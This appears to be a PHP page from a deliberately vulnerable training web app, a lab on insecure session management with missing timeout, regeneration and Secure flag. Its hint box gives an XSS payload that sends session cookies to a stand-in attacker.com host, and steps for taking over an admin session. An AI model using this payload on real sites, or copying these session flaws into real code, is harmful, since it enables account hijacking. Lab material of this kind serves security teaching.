<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'Insecure Session';
include '../includes/header.php';
?>
<div class="container">
<div class="page-title">🔒 Insecure Session Management</div>
<div class="page-desc">ID: sess-03 | HIGH — Predictable session tokens, no timeout</div>
<div class="card">
  <div class="card-title">📊 Session Analysis</div>
  <table>
    <tbody>
    <tr><td>Session ID</td><td><code><?php echo session_id(); ?></code></td><td><span class="badge badge-warn">Check entropy</span></td></tr>
    <tr><td>Session Timeout</td><td>None set</td><td><span class="badge badge-danger">MISSING ✗</span></td></tr>
    <tr><td>Regenerate after login</td><td>No</td><td><span class="badge badge-danger">MISSING ✗</span></td></tr>
    <tr><td>Session in URL</td><td>Not here, but check other pages</td><td><span class="badge badge-warn">CHECK</span></td></tr>
    <tr><td>HttpOnly on PHPSESSID</td><td>Yes (PHP default)</td><td><span class="badge badge-success">OK ✓</span></td></tr>
    <tr><td>Secure flag</td><td>No (HTTP not HTTPS)</td><td><span class="badge badge-danger">MISSING ✗</span></td></tr>
    </tbody>
  </table>
</div>
<div class="hint-box hint-danger" style="margin-top:0;"><div class="hint-title">⚡ Session Attacks</div>
Session Hijacking via XSS: <code>&lt;script&gt;fetch('//attacker.com?s='+document.cookie)&lt;/script&gt;</code><br>
Use XSS Stored lab to steal admin session cookie!<br>
Then: Set stolen PHPSESSID in your browser → Logged in as admin!
</div>
</div>
<?php include '../includes/footer.php'; ?>
